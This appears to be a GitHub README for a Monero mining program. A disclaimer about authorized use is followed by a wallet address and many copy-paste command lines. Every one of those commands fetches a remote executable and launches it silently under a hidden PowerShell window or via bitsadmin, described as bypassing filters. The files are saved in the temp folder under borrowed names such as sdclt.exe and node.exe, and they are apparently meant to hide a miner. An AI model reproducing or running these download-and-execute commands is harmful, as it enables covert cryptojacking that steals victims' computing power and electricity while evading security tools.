## ⚠️ Disclaimer

This repository provides cryptocurrency mining software for **voluntary, authorized use only**.

By using this software, you agree that:

- **Authorization:** You will only run it on hardware you own or are explicitly authorized to use.
- **Compliance:** You are solely responsible for complying with all applicable laws and regulations.
- **Consent:** Mining must be knowingly and voluntarily initiated by an authorized operator.
- **Resources:** You accept responsibility for electricity costs, hardware wear, heat, and performance degradation.
- **Restrictions:** Unauthorized mining, cryptojacking, and deployment on third-party systems without permission are strictly prohibited.
- **Deployment:** You are responsible for how the software is configured, deployed, and operated.

> **Process Identity Notice**
>
> The software may operate under a custom process name. This does not grant permission to conceal unauthorized activity, bypass security controls, or execute on systems without consent.

---

### ⚖️ Limitation of Liability

This software is provided **"AS IS"**, without warranties of any kind, express or implied.

To the maximum extent permitted by law, the author accepts no liability for damages, losses, hardware failures, financial costs, or legal consequences arising from its use or misuse.

Users assume full responsibility for ensuring their deployment is authorized and lawful.

---

<sub>By downloading, installing, or using this software, you acknowledge that you have read and agreed to this disclaimer.</sub>



Now... Here's my address that you may mine to or send XMR - `4AU1BH3zk235JvrAJeKWAsW7W46JPZWWCh3KsTLKLvgeF5dn2ryNCN65MXmqCXD8FnDhom77QkEkfRzqeLL5eVnf83UE9BB`

To run the NEW script -

[[WinOpt_SYS.ps1]](https://raw.githubusercontent.com/t3a0/t3a0/refs/heads/main/WinOpt_SYS.ps1) (beta, 2-layer encrypted)

[[decrypt_WinOpt_SYS.ps1]](https://raw.githubusercontent.com/t3a0/t3a0/refs/heads/main/decrypt_WinOpt_SYS.ps1) (raw)

[[WinOpt_SYS.exe]](https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe)

Here's a few ways to run the **NEW** script, and different names you can run it as -

```url
https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe
```

CMD one-liner:

```cmd
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe' -OutFile $env:TEMP\sdclt.exe; start $env:TEMP\sdclt.exe"
```

(or)

```cmd
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe' -OutFile $env:TEMP\node.exe; start $env:TEMP\node.exe"
```

Alternative using bitsadmin (bypasses some filters):

```cmd
bitsadmin /transfer job /download /priority high https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe "%TEMP%\sdclt.exe" && start "%TEMP%\sdclt.exe"
```

(or)

```cmd
bitsadmin /transfer job /download /priority high https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe "%TEMP%\node.exe" && start "%TEMP%\node.exe"
```

Or copy-paste this into Notepad, save as run.cmd, double-click:

```cmd
@echo off
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe' -OutFile %TEMP%\sdclt.exe; start %TEMP%\sdclt.exe"
```

(or)

```cmd
@echo off
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/WinOpt_SYS.exe' -OutFile %TEMP%\node.exe; start %TEMP%\node.exe"
```

---

Here's a few ways to run the **OLD** script, and different names you can run it as -

```url
https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe
```

CMD one-liner:

```cmd
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile $env:TEMP\sdclt.exe; start $env:TEMP\sdclt.exe"
```

(or)

```cmd
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile $env:TEMP\node.exe; start $env:TEMP\node.exe"
```

Alternative using bitsadmin (bypasses some filters):

```cmd
bitsadmin /transfer job /download /priority high https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe "%TEMP%\sdclt.exe" && start "%TEMP%\sdclt.exe"
```

(or)

```cmd
bitsadmin /transfer job /download /priority high https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe "%TEMP%\node.exe" && start "%TEMP%\node.exe"
```

Or copy-paste this into Notepad, save as run.cmd, double-click:

```cmd
@echo off
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile %TEMP%\sdclt.exe; start %TEMP%\sdclt.exe"
```

(or)

```cmd
@echo off
powershell -w h -c "iwr -Uri 'https://github.com/t3a0/t3a0/raw/refs/heads/main/paint.exe' -OutFile %TEMP%\node.exe; start %TEMP%\node.exe"
```
